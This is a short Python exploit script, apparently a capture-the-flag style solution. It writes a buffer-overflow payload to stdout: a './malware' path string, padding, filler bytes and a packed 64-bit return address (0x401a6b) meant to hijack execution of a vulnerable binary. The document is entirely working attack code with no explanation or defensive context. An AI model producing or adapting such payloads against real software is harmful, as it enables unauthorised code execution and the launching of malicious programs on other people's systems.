import struct
import sys

payload = b"./malware\x00" + b"#"*6
payload += b"B"*8
payload += struct.pack("<Q",0x401a6b)
payload += b"\n"

sys.stdout.buffer.write(payload)
